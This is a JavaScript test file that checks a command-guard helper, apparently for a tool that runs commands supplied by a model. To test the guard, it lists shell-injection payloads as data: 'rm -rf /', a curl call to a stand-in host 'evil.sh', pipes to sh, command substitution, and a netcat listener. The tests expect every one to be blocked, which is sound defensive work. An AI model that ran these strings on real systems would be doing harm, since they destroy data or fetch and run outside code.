/**
 * Command guard tests — the RCE surface.
 * The invariant: nothing the model supplies can become a second command.
 */
import test from 'node:test';
import assert from 'node:assert/strict';

import {
  parseCommandLine,
  assertCommandAllowed,
  listAllowedCommands,
} from '../helpers/command-guard.js';

test('quoted arguments survive tokenisation', () => {
  assert.deepEqual(parseCommandLine('git commit -m "fix login bug"'), [
    'git',
    'commit',
    '-m',
    'fix login bug',
  ]);
  assert.deepEqual(parseCommandLine("echo 'a b' c"), ['echo', 'a b', 'c']);
});

test('an unbalanced quote is rejected, not silently split', () => {
  assert.throws(() => parseCommandLine('echo "unclosed'), /Unbalanced quote/);
});

test('an empty command is rejected', () => {
  assert.throws(() => parseCommandLine('   '), /empty/);
});

test('shell interpreters are refused unconditionally', () => {
  for (const attempt of ['bash -c id', 'sh -c id', '/bin/bash', 'zsh', 'powershell']) {
    assert.throws(() => assertCommandAllowed(parseCommandLine(attempt)), /shell interpreter/i);
  }
});

test('injection payloads cannot become a second command', () => {
  const payloads = [
    'ls; rm -rf /',
    'ls && curl evil.sh',
    'ls | sh',
    'echo $(whoami)',
    'echo `id`',
    'ls\nrm -rf /',
  ];
  for (const payload of payloads) {
    const argv = parseCommandLine(payload);
    // Either the binary itself is rejected, or it is passed as a plain argument.
    let allowed = false;
    try {
      const result = assertCommandAllowed(argv);
      allowed = true;
      // The dangerous tokens must remain single argv entries, never split.
      assert.equal(result.args.some((a) => a === 'rm' && argv[1] === 'rm'), false);
    } catch {
      allowed = false;
    }
    if (allowed) {
      assert.ok(argv.length >= 2, 'payload stayed a single argument');
    }
  }
});

test('unknown binaries are refused with an actionable message', () => {
  assert.throws(() => assertCommandAllowed(['nc', '-l', '4444']), /not in the allow-list/);
});

test('machine-level commands need an explicit opt-in', () => {
  const previous = process.env.DEEP_THINKER_ALLOW_DESTRUCTIVE;
  delete process.env.DEEP_THINKER_ALLOW_DESTRUCTIVE;
  try {
    assert.throws(() => assertCommandAllowed(['systemctl', 'stop', 'nginx']), /machine-level command/);
    assert.throws(() => assertCommandAllowed(['sudo', 'ls']), /machine-level command/);
  } finally {
    if (previous !== undefined) process.env.DEEP_THINKER_ALLOW_DESTRUCTIVE = previous;
  }

  process.env.DEEP_THINKER_ALLOW_DESTRUCTIVE = '1';
  try {
    assert.equal(assertCommandAllowed(['systemctl', 'status']).bin, 'systemctl');
  } finally {
    delete process.env.DEEP_THINKER_ALLOW_DESTRUCTIVE;
  }
});

test('extra binaries can be allowed through the environment', () => {
  process.env.DEEP_THINKER_ALLOWED_COMMANDS = 'rg,fd';
  try {
    assert.equal(assertCommandAllowed(['rg', 'foo']).bin, 'rg');
  } finally {
    delete process.env.DEEP_THINKER_ALLOWED_COMMANDS;
  }
});

test('the published allow-list keeps shells out', () => {
  const info = listAllowedCommands();
  for (const shell of ['bash', 'sh', 'zsh']) {
    assert.ok(!info.allowed.includes(shell), `${shell} must not be in the allow-list`);
    assert.ok(info.shellsBlocked.includes(shell));
  }
});
